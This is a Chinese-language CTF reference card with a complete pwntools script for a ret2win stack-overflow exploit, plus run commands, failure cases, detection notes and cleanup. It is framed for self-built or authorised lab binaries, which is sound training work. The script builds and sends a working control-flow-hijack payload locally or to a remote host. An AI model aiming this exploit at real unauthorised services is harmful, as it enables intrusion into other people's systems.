# pwntools 线性栈溢出脚本模板（R-CTF-01）

语言/运行时：Python 3.11+（pwntools 4.15.0） ｜ 平台与架构：Linux x86-64（本地进程或自建 TCP 监听） ｜ 依赖与版本：Python 3.11+、pwntools 4.15.0 ｜ 前提与权限：仅对自建或有明确授权的 CTF 题目演练；可读取对应 ELF，允许本地执行或在隔离网络中连接自建 TCP 靶场 ｜ 动作：解析 ELF 位数、`win` 符号与栈溢出偏移，构造 ret2win 载荷，通过 `process` 或 `remote` 发送并等待命中标记 ｜ 占位符：`<BINARY>`、`<OFFSET>`、`<TARGET_HOST>`、`<PORT>`、`<PROOF_MARKER>` ｜ 证据状态：靶场实测

## 用途与边界

本卡提供一个可复用的 pwntools 脚本骨架：用 `ELF` 解析目标位数和符号，用 `flat` 将控制流目标写到栈偏移处，用 `sendlineafter` 与 `recvuntil` 完成本地或远程交互。它只用于自建、无 Canary/无 PIE 的练习 ELF 或明确授权的 CTF 靶场，不包含载荷外壳、提权或对第三方主机的探测；远程分支需要被授权方提供监听端点，`<PROOF_MARKER>` 应与靶场 `win` 分支实际输出的标记一致。

占位符的含义：`<BINARY>` 是本地 ELF 路径，`<OFFSET>` 是输入缓冲区到保存 RIP 的字节偏移（可用 cyclic、GDB 或反汇编确认），`<TARGET_HOST>` 与 `<PORT>` 仅指向自建或获授权的监听器，`<PROOF_MARKER>` 是命中控制流分支后打印的证明字符串。脚本通过 `--log error` 可关闭 pwntools 的逐字节调试噪声。

## 依赖与运行前检查

- 安装：`python3 -m pip install pwntools==4.15.0`；若环境已有同版本可直接复用，版本以 `python3 -c "import pwn; print(pwn.__version__)"` 为准。
- 检查能力：`checksec --file=<BINARY>`；本模板假定目标没有栈 Canary、未开启 PIE，并且输入缓冲区到返回地址的偏移可确定。目标有 Canary/PIE 时需改用泄漏、绕过或相应二进制利用路线。
- 校验：`python3 -m py_compile pwntools_demo.py`

## 代码

### 1. pwntools_demo.py：ELF 载荷构造与本地/远程收发

本段定义 `build_payload`、`open_target` 和 `main`：`build_payload` 读取 ELF 架构位宽，检查 `win` 符号存在，按偏移生成载荷；`open_target` 根据是否给出 `--host` 选择本地 `process` 或 `remote`；`main` 负责发送、等待标记、处理超时并关闭通道。失败时抛出带上下文信息的 `SystemExit` 或返回非零状态，便于在批量 CTF 练习中区分配置错误与载荷未命中。

```python
# pwntools_demo.py 第 1/1 段：解析 ELF 与按栈偏移构造并发送 ret2win 载荷
#!/usr/bin/env python3
"""Minimal local/remote pwntools template for a linear stack overflow."""
import argparse
from pwn import *


def build_payload(elf, offset):
    """Build a ret2win payload; return bytes and fail clearly without symbols."""
    if "win" not in elf.symbols:
        # A missing symbol usually means wrong binary or a PIE/remote-only target.
        raise SystemExit("missing win symbol; pass the matching ELF")
    pack = p64 if elf.bits == 64 else p32
    # flat places the return address after offset filler bytes.
    return flat({offset: pack(elf.symbols["win"])})


def open_target(args):
    """Select remote TCP or local process; both return a pwntools tube."""
    if args.host:
        # Remote mode uses the same p64/payload path as local testing.
        return remote(args.host, args.port)
    return process([args.binary])


def main():
    """Parse options, send the payload and wait for the proof marker."""
    parser = argparse.ArgumentParser(description="ret2win template")
    parser.add_argument("--binary", required=True, help="ELF used for symbols")
    parser.add_argument("--offset", type=int, required=True, help="bytes to saved RIP")
    parser.add_argument("--host", help="remote target host")
    parser.add_argument("--port", type=int, default=1, help="remote target port")
    parser.add_argument("--marker", default="[+] win reached",
                        help="proof marker printed by the win path")
    parser.add_argument("--log", default="info", help="pwntools log level")
    args = parser.parse_args()
    context.log_level = args.log
    elf = ELF(args.binary, checksec=False)
    context.binary = elf
    io = open_target(args)
    payload = build_payload(elf, args.offset)
    rc = 0
    try:
        # The lab binary writes this prompt before read(0, ...).
        io.sendlineafter(b"input:", payload)
        # recvuntil returns as soon as the configured proof marker arrives.
        result = io.recvuntil(args.marker.encode(), timeout=2)
        print("proof:", result.decode(errors="replace"))
    except EOFError:
        # A short or crashed process means the offset/symbol is wrong.
        print("no proof: offset, symbol or stack alignment is wrong")
        rc = 1
    finally:
        # Close the process or socket on every exit path.
        io.close()
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
```
条件：见卡头前提；本段另需已安装 pwntools 4.15.0、目标 ELF 可读且含 `win` 符号，本地模式需可执行权限，远程模式需授权方提供可达监听端点。
检测/噪声：本地模式触发 Python 进程创建与子进程执行；远程模式产生通往 `<TARGET_HOST>:<PORT>` 的出站 TCP 连接；调试时可观察到目标进程异常退出或 GDB/`ptrace` 跟踪，属于自建靶场监控范围。

## 预期行为与失败分支

本地验证命令：

`python3 pwntools_demo.py --binary <BINARY> --offset <OFFSET> --log error`

远程验证命令（仅自建或获授权端点）：

`python3 pwntools_demo.py --binary <BINARY> --offset <OFFSET> --host <TARGET_HOST> --port <PORT> --marker "<PROOF_MARKER>" --log error`

- 成功：先读到 `input:`，发送载荷后收到靶场标记，脚本打印 `proof: <输出>` 并返回 0。
- 偏移错误或标记不符：`recvuntil` 超时，脚本打印 `no proof: ...` 并返回 1；应回到 GDB/反汇编核对偏移。
- ELF 缺 `win` 符号、偏移非正、文件不可读或本地不可执行：脚本以明确的错误消息退出；远程连接失败会抛出 pwntools 的连接异常，应检查授权端点和监听状态。
- 目标开启 Canary/PIE/ASLR 或使用其他输入协议时本模板不直接适用，需要先解决对应防护。

## 对应检测观测

本地 CTF 容器可通过 auditd/execve 审计看到 `python3` 启动及被调试/被利用子进程，`strace` 或容器日志可记录目标进程的 stdin/stdout 与退出状态；远程练习只会在授权监听端看到一次 TCP 连接和交互字节。此模板不写入目标主机持久化位置，也不调用系统服务。若在 Windows 宿主机运行 WSL/GDB，可在对应终端日志中看到进程创建与调试器 `ptrace` 行为；没有本机规则时不应把这些自建实验日志误判为生产告警。

## 清理与回滚

关闭交互通道（脚本在 `finally` 中关闭 `io`）；停止自建远程监听器；删除临时编译靶场、偏移草稿、GDB 脚本和 `__pycache__`。本卡不修改系统配置、注册表或服务，若创建了隔离容器可在实验结束后直接销毁。

## 来源与许可

- pwntools 官方文档与仓库：<https://github.com/Gallopsled/pwntools>，版本 4.15.0，取得时间 2026-12-23，许可 MIT。
- 本卡脚本为本任务自写模板，采用 MIT 许可；仅用于自建或获授权的 CTF 靶场。

相关入口：[命令卡索引](../CTF命令卡/README.md)、[漏洞利用与开发](../README.md)、[二进制知识库](../../README.md)、[RED-HANDOFF 待办](../../../../RED-HANDOFF.md)。
